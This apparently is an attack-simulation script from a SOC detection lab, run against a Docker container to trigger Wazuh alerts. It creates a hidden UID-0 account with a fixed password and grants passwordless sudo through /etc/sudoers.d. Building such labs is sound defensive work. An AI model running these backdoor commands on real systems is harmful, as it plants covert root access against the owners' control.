#!/bin/bash
# Author: Novi Sushmita
# Stage 03: a post-break-in move. On office-1 the attacker makes a hidden admin for themselves
# and a quiet way back to root. Both land in /var/log/auth.log and in /etc, which the agent watches.
# Run from the repo root:
#   bash stage-03-suspicious-account/attack.sh
set -e

echo "[*] creating a hidden second-root account 'sysbackup' (UID 0) on office-1..."
docker exec soc-office-1 sh -c '
useradd -M -o -u 0 -g 0 -s /bin/bash sysbackup
echo "sysbackup:H1dden-r00t" | chpasswd
'

echo "[*] giving the 'staff' user passwordless sudo via /etc/sudoers.d ..."
docker exec soc-office-1 sh -c 'echo "staff ALL=(ALL) NOPASSWD:ALL" > /etc/sudoers.d/staff && chmod 440 /etc/sudoers.d/staff'

echo
echo "Done. Wazuh should flag a new user and a change under /etc for office-1 (see this stage README)."
